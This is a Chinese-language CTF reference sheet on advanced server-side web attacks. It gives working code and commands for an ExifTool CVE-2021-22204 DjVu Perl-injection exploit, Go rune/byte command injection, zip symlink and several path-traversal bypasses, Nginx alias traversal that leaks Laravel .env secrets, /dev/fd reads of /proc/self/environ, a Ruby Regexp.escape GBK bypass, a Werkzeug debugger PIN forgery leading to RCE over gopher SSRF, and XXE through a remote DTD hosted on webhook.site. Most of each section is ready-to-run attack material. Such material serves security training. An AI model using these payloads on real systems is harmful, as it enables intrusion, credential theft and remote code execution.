# CTF Web - 高级服务端技术

## 目录
- [ExifTool CVE-2021-22204 — DjVu Perl 注入（0xFun 2026）](#exiftool-cve-2021-22204--djvu-perl-injection-0xfun-2026)
- [Go Rune/Byte 长度不匹配 + 命令注入（VuwCTF 2025）](#go-runebyte-length-mismatch--command-injection-vuwctf-2025)
- [Zip 符号链接路径遍历（UTCTF 2024）](#zip-symlink-path-traversal-utctf-2024)
- [路径遍历绕过技术](#path-traversal-bypass-techniques)
  - [花括号剥离](#brace-stripping)
  - [双重 URL 编码](#double-url-encoding)
  - [Python os.path.join](#python-ospathjoin)
- [Nginx Alias 遍历泄露 .env（VolgaCTF 2018）](#nginx-alias-traversal-to-leak-env-volgactf-2018)
- [/dev/fd 符号链接绕过 /proc 过滤（Google CTF 2017）](#devfd-symlink-to-bypass-proc-filter-google-ctf-2017)
- [Unicode 同形字路径遍历 U+2E2E（CSAW 2017）](#unicode-homoglyph-path-traversal-u2e2e-csaw-2017)
- [Ruby Regexp.escape 多字节字符绕过（Square CTF 2017）](#ruby-regexpescape-multibyte-character-bypass-square-ctf-2017)
- [Flask/Werkzeug 调试模式利用](#flaskwerkzeug-debug-mode-exploitation)
- [带外部 DTD 过滤绕过的 XXE](#xxe-with-external-dtd-filter-bypass)
- [路径遍历：URL 编码斜杠绕过](#path-traversal-url-encoded-slash-bypass)

另见：[server-side-advanced-2.md](server-side-advanced-2.md) 了解第 2 部分（SSRF 到 Docker、Castor XML、Apache ErrorDocument、SQLite 路径遍历、HQL 不间断空格、base64 路径遍历、8.3 短文件名绕过、parse_url @ 绕过、PHP zip:// LFI、XSS 到 SSTI、INSERT 列偏移、会话 cookie 伪造）。另见：[server-side-advanced-3.md](server-side-advanced-3.md) 了解第 3 部分（WAV 多语言文件、多斜杠 URL 绕过、Xalan math:random、SoapClient CRLF、gopher 无主机、SSRF 凭据泄露）。另见：[server-side-advanced-4.md](server-side-advanced-4.md) 了解第 4 部分（WeasyPrint SSRF、MongoDB 正则注入、Pongo2 SSTI、ZIP PHP webshell、basename() 绕过、wget CRLF SMTP、Gopher→MySQL SQLi、React Server Components RCE、AMQP/TLS sslsplit、CairoSVG XXE、Bazaar 仓库重建）。

---

## ExifTool CVE-2021-22204 — DjVu Perl 注入（0xFun 2026）

**受影响版本：** ExifTool ≤ 12.23

**漏洞：** DjVu ANTa 注解块被 Perl `eval` 解析。

**构造最小 DjVu 利用：**
```python
import struct

def make_djvu_exploit(command):
    # ANTa chunk with Perl injection
    ant_data = f'(metadata "\\c${{{command}}}")'.encode()

    # INFO chunk (1x1 image)
    info = struct.pack('>HHBBii', 1, 1, 24, 0, 300, 300)

    # Build DJVU FORM
    djvu_body = b'DJVU'
    djvu_body += b'INFO' + struct.pack('>I', len(info)) + info
    if len(info) % 2: djvu_body += b'\x00'
    djvu_body += b'ANTa' + struct.pack('>I', len(ant_data)) + ant_data
    if len(ant_data) % 2: djvu_body += b'\x00'

    # FORM header
    # AT&T = optional 4-byte prefix; FORM = IFF chunk type (separate fields)
    djvu = b'AT&T' + b'FORM' + struct.pack('>I', len(djvu_body)) + djvu_body
    return djvu

exploit = make_djvu_exploit("system('cat /flag.txt')")
with open('exploit.djvu', 'wb') as f:
    f.write(exploit)
```

**检测：** 检查 ExifTool 版本。DjVu 格式是经典的攻击载体。将构造好的 DjVu 上传到任何使用 ExifTool 处理图像的端点。

---

## Go Rune/Byte 长度不匹配 + 命令注入（VuwCTF 2025）

**模式（Go Go Cyber Ranger）：** Go 校验 `len([]rune(input)) > 32`，但复制的是 `len([]byte(input))` 字节。

**关键洞察：** 多字节 UTF-8 字符（emoji = 4 字节）计为 1 个 rune 但占 4 个字节 → 溢出。

**利用：** 8 个 emoji（32 字节，8 个 rune）+ `";cmd\n"` = 共 40 字节，通过 32 个 rune 的检查但溢出到相邻缓冲区。

```bash
# If flag check uses: exec.Command("/bin/sh", "-c", fmt.Sprintf("test \"%s\" = \"%s\"", flag, input))
# Inject: ";od f*\n"
payload='🔥🔥🔥🔥🔥🔥🔥🔥";od f*\n'
curl -X POST http://target/check -d "secret=$payload"
```

**检测：** 对 `[]rune` 做长度检查随后进行字节级操作（复制、缓冲区写入）的 Go Web 应用。在 Go 中始终检查 rune/byte 不匹配问题。

---

## Zip 符号链接路径遍历（UTCTF 2024）

**模式（Schrödinger）：** 服务器解压上传的 ZIP 时不检查符号链接。

```bash
# Create symlink to target file, zip with -y to preserve
ln -s /path/to/flag.txt file.txt
zip -y exploit.zip file.txt
# Upload → server follows symlink → exposes file content
```

**检测：** 任何上传+解压端点。`zip -y` 会保留符号链接。许多 zip 解压工具默认跟随符号链接。

---

## 路径遍历绕过技术

### 花括号剥离
`{.}{.}/flag.txt` → 处理后得到 `../flag.txt`

### 双重 URL 编码
`%252E%252E%252F` → 经过两次解码后得到 `../`

### Python os.path.join
`os.path.join('/app/public', '/etc/passwd')` → `/etc/passwd`（绝对路径会忽略前缀）

---

### Nginx Alias 遍历泄露 .env（VolgaCTF 2018）

**模式：** Nginx `alias` 配置错误会在 `location` 块的路径不以 `/` 结尾而 `alias` 却以之结尾时导致路径遍历。路径剩余部分被不安全地追加，允许用 `..` 遍历出该别名目录。

```nginx
# Vulnerable Nginx configuration:
location /laravel {
    alias /var/www/html/public/;
}
# Note: /laravel has NO trailing slash, but alias has one
# This creates a join mismatch: /laravel<anything> maps to /var/www/html/public/<anything>
```

```bash
# Exploit: traverse out of the public/ directory to read .env
GET /laravel../.env HTTP/1.1
# Nginx resolves: alias "/var/www/html/public/" + "../.env" = /var/www/html/.env

# Read application source
GET /laravel../app/Http/Controllers/AuthController.php HTTP/1.1

# Read other config files
GET /laravel../config/database.php HTTP/1.1
GET /laravel../storage/logs/laravel.log HTTP/1.1
```

```python
import requests

target = "http://target"

# Leak Laravel .env file (contains APP_KEY, DB credentials, etc.)
r = requests.get(f"{target}/laravel../.env")
if r.status_code == 200:
    print("[+] .env contents:")
    print(r.text)
    # Look for APP_KEY, DB_PASSWORD, API keys, etc.
```

**检测清单：**
```text
# Test for the misconfiguration on common paths:
/static../
/assets../
/public../
/media../
/uploads../
/laravel../
# Any location block using alias without matching trailing slashes
```

**关键洞察：** 当 Nginx `location` 指令缺少尾斜杠而其 `alias` 有尾斜杠时，路径会被不安全地拼接，允许用 `..` 遍历出被 alias 的目录。这是 Laravel 部署中常见的配置错误，其中 `/laravel` 映射到 `public/` 目录。始终检查 `location` 与 `alias` 指令之间的尾斜杠是否不匹配。

---

## Unicode 同形字路径遍历 U+2E2E（CSAW 2017）

**模式：** U+2E2E（REVERSED QUESTION MARK，UTF-8：`E2 B8 AE`）在某些 Python HTTP 后端和 Unicode 规范化层中会规范化为句点（U+002E，0x2E）。发送 `%E2%B8%AE%E2%B8%AE/flag.txt` 可绕过 ASCII 点号检查（`..` 被阻止），而解析后的路径变为 `../flag.txt`。

```bash
# Standard path traversal blocked by ASCII dot check:
curl "http://target/files/../../flag.txt"   # blocked: contains ".."

# U+2E2E homoglyph bypass:
curl "http://target/files/%E2%B8%AE%E2%B8%AE/flag.txt"
# Backend normalizes E2B8AE → 0x2E (period), resolves as ../flag.txt
```

```python
import requests

# U+2E2E = REVERSED QUESTION MARK (⸮), UTF-8: 0xE2 0xB8 0xAE
# Normalizes to FULL STOP (.) in NFKC/NFC after some transformations

homoglyph_dot = '\u2E2E'
payload = f"{homoglyph_dot}{homoglyph_dot}/flag.txt"

r = requests.get(f"http://target/files/{payload}")
# If backend normalizes Unicode before filesystem access but after validation:
print(r.text)
```

**其他可尝试的 Unicode 点号同形字：**
```text
U+2E2E  ⸮  REVERSED QUESTION MARK  (E2 B8 AE) → .
U+FF0E  ．  FULLWIDTH FULL STOP     (EF BC 8E) → .
U+2024  ․  ONE DOT LEADER          (E2 80 A4) → .
U+FE52  ﹒  SMALL FULL STOP        (EF B9 92) → .
```

**关键洞察：** 校验层与执行层之间的 Unicode 规范化不一致，使得利用非 ASCII 点号同形字进行路径遍历成为可能。U+2E2E 是全角技巧（U+FF0E）之外较少人知的替代品。测试规范化形式 NFKC 和 NFC——Python 的 `unicodedata.normalize('NFKC', char)` 可以揭示每个字符会折叠成什么。

---

## Ruby Regexp.escape 多字节字符绕过（Square CTF 2017）

**模式：** Ruby 的 `Regexp.escape` 按字节处理。`%bf` 字节后跟 `%5c`（反斜杠）会形成一个合法的 GBK/Big5 多字节字符，从而消耗掉反斜杠。这使得后续字符未被转义，破坏了预期的正则转义。

```ruby
# Regexp.escape escapes special chars by prepending backslash
# e.g., Regexp.escape("a.b") → "a\\.b"

# Vulnerability: byte 0xBF followed by 0x5C (backslash) is a valid GBK character
# Regexp.escape sees 0xBF → not a special char, passes through
# Then sees 0x5C → escapes it to 0x5C 0x5C (double backslash)
# But in GBK: 0xBF 0x5C is ONE character (the lead byte absorbs the backslash)
# So the "escape" produces: 0xBF 0x5C 0x5C = GBK_char + 0x5C
# The second backslash then escapes the NEXT character, not the intended one

# Result: subsequent input characters become unescaped in the regex
```

```python
# In a CTF context: HTTP request with GBK lead byte in parameter
import requests

# %bf%5c in URL-encoded form — in GBK this is one character
# When Ruby calls Regexp.escape on the input, the backslash is consumed
payload = "\xbf\x5c" + ".*"   # GBK char eats the backslash; .* is now unescaped in regex

r = requests.get("http://target/search", params={"q": payload})
# If backend uses: /#{Regexp.escape(params[:q])}/  as a regex pattern
# The .* passes through unescaped, matching any string
```

**利用场景：**
```ruby
# Vulnerable code:
pattern = /#{Regexp.escape(user_input)}/
if flag.match(pattern)
  puts "Match!"
end

# Inject: "\xbf\x5c.*" → Regexp.escape produces "\xbf\\\\..*"
# In GBK context: first two bytes are one char, leaving ".*" unescaped
# Pattern becomes: /\xbf\\.*/ which in GBK matches the flag (greedy .*)
```

**关键洞察：** 字节级转义函数易受多字节字符注入影响。GBK/Big5 前导字节（0xBF）后跟 0x5C 会形成一个合法的单字符，消耗掉 `Regexp.escape` 刚刚添加的反斜杠。这导致后续字符未被转义。在 Ruby 正则校验中检查对非 ASCII 输入的处理，尤其是当应用支持 CJK 字符集时。

---

## /dev/fd 符号链接绕过 /proc 过滤（Google CTF 2017）

**模式：** 当应用在文件读取参数中过滤 `/proc` 以防止访问进程信息时，`/dev/fd` 提供了一条替代路径，因为它在 Linux 上是指向 `/proc/self/fd` 的符号链接。

```bash
# Bypass /proc filter to read environment variables
curl "http://target/?f=/dev/fd/../environ"
# /dev/fd -> /proc/self/fd, then ../ traverses to /proc/self/

# Read command line
curl "http://target/?f=/dev/fd/../cmdline"

# Read memory maps
curl "http://target/?f=/dev/fd/../maps"

# Read specific file descriptor contents
curl "http://target/?f=/dev/fd/0"   # stdin
curl "http://target/?f=/dev/fd/1"   # stdout
curl "http://target/?f=/dev/fd/3"   # often a database or config file
```

**其他 /proc 过滤绕过路径：**
```text
/dev/fd/../environ         # → /proc/self/environ
/dev/fd/../cmdline         # → /proc/self/cmdline
/dev/fd/../maps            # → /proc/self/maps
/dev/fd/../status          # → /proc/self/status
/dev/fd/../cwd/app.py      # → /proc/self/cwd/app.py (working dir)
/dev/stdin/../environ      # /dev/stdin → /proc/self/fd/0, then ../
```

**关键洞察：** 在 Linux 上 `/dev/fd` 是指向 `/proc/self/fd` 的符号链接。用 `../` 向上遍历即可到达 `/proc/self/`，绕过对字面字符串 `/proc` 的黑名单检查。同样地，`/dev/stdin`、`/dev/stdout` 和 `/dev/stderr` 都链接到 `/proc/self/fd/`，可用作遍历的转向点。当 `/proc` 被加入黑名单时，始终测试这些替代路径。

---

## Flask/Werkzeug 调试模式利用

**模式（Meowy，Nullcon 2026）：** 启用了 Werkzeug 调试器且会话密钥较弱的 Flask 应用。

**攻击链：**
1. **会话密钥暴力破解：** 当密钥由弱 RNG 生成时（例如 `random_word` 库、短字符串）：
   ```bash
   flask-unsign --unsign --cookie "eyJ..." --wordlist wordlist.txt
   # Or brute-force programmatically:
   for word in wordlist:
       try:
           data = decode_flask_cookie(cookie, word)
           print(f"Secret: {word}, Data: {data}")
       except: pass
   ```
2. **伪造管理员会话：** 一旦知道密钥，伪造 `is_admin=True`：
   ```bash
   flask-unsign --sign --cookie '{"is_admin": true}' --secret "found_secret"
   ```
3. **通过 pycurl 的 SSRF：** 如果 `/fetch` 端点使用 pycurl，目标为 `http://127.0.0.1/admin/flag`
4. **请求头绕过：** 某些端点会检查 `X-Fetcher` 或类似的自定义请求头——在 SSRF 请求中带上它们

**Werkzeug 调试器 RCE：** 如果 `/console` 可访问：
1. **通过 SSRF 读取系统标识符：** `/etc/machine-id`、`/sys/class/net/eth0/address`
2. **获取控制台 SECRET：** 获取 `/console` 页面，从 HTML 中提取 `SECRET = "..."` 
3. **计算 PIN cookie：**
   ```python
   import hashlib
   h = hashlib.sha1()
   for bit in (username, "flask.app", "Flask", modfile, str(node), machine_id):
       h.update(bit.encode() if isinstance(bit, str) else bit)
   h.update(b"cookiesalt")
   cookie_name = "__wzd" + h.hexdigest()[:20]
   h.update(b"pinsalt")
   num = f"{int(h.hexdigest(), 16):09d}"[:9]
   pin = "-".join([num[:3], num[3:6], num[6:]])
   pin_hash = hashlib.sha1(f"{pin} added salt".encode()).hexdigest()[:12]
   ```
4. **通过 gopher SSRF 执行：** 如果直接访问被阻止，使用 gopher 发送带 PIN cookie 的 HTTP 请求：
   ```python
   cookie = f"{cookie_name}={int(time.time())}|{pin_hash}"
   req = f"GET /console?__debugger__=yes&cmd={cmd}&frm=0&s={secret} HTTP/1.1\r\nHost: 127.0.0.1:5000\r\nCookie: {cookie}\r\n\r\n"
   gopher_url = "gopher://127.0.0.1:5000/_" + urllib.parse.quote(req)
   # SSRF to gopher_url
   ```

**关键洞察：** 即使 Werkzeug 控制台只能从 localhost 访问，SSRF + gopher 协议的组合也能实现完整的 PIN 绕过与 RCE。PIN 信任 cookie 无需实际输入 PIN 即可认证会话。

---

## 带外部 DTD 过滤绕过的 XXE

**模式（PDFile，PascalCTF 2026）：** 上传端点会过滤上传 XML 中的关键字（“file”、“flag”、“etc”），但通过 HTTP 获取的外部 DTD 不会被过滤。

**技术：** 在 webhook.site 或攻击者服务器上托管恶意 DTD：
```xml
<!-- Remote DTD (hosted on webhook.site) -->
<!ENTITY % data SYSTEM "file:///app/flag.txt">
<!ENTITY leak "%data;">
```

```xml
<!-- Uploaded XML (clean, passes filter) -->
<?xml version="1.0"?>
<!DOCTYPE book SYSTEM "http://webhook.site/TOKEN">
<book><title>&leak;</title></book>
```

**关键洞察：** XML 解析器获取并处理外部 DTD 时不会应用上传关键字过滤器。响应会在解析后的字段中包含 flag。

**使用 webhook.site API 搭建：**
```python
import requests
TOKEN = requests.post("https://webhook.site/token").json()["uuid"]
dtd = '<!ENTITY % d SYSTEM "file:///app/flag.txt"><!ENTITY leak "%d;">'
requests.put(f"https://webhook.site/token/{TOKEN}/request/...",
             json={"default_content": dtd, "default_content_type": "text/xml"})
```

---

## 路径遍历：URL 编码斜杠绕过

**`%2f` 绕过：** Nginx 路由匹配不解码 `%2f`，但文件系统会解码：
```bash
curl 'https://target/public%2f../nginx.conf'
# Nginx sees "/public%2f../nginx.conf" → matches /public/ route
# Filesystem resolves to /public/../nginx.conf → /nginx.conf
```
**还可尝试：** 用 `%2e` 代替点号、双重编码 `%252f`、Windows 上的反斜杠 `\`。

---

关于 WeasyPrint SSRF、MongoDB 正则注入、Pongo2 SSTI、ZIP PHP webshell、basename() 绕过、wget CRLF SMTP、Gopher→MySQL SQLi、React Server Components RCE、AMQP/TLS 拦截、CairoSVG XXE 以及 Bazaar 仓库重建，参见 [server-side-advanced-4.md](server-side-advanced-4.md)。
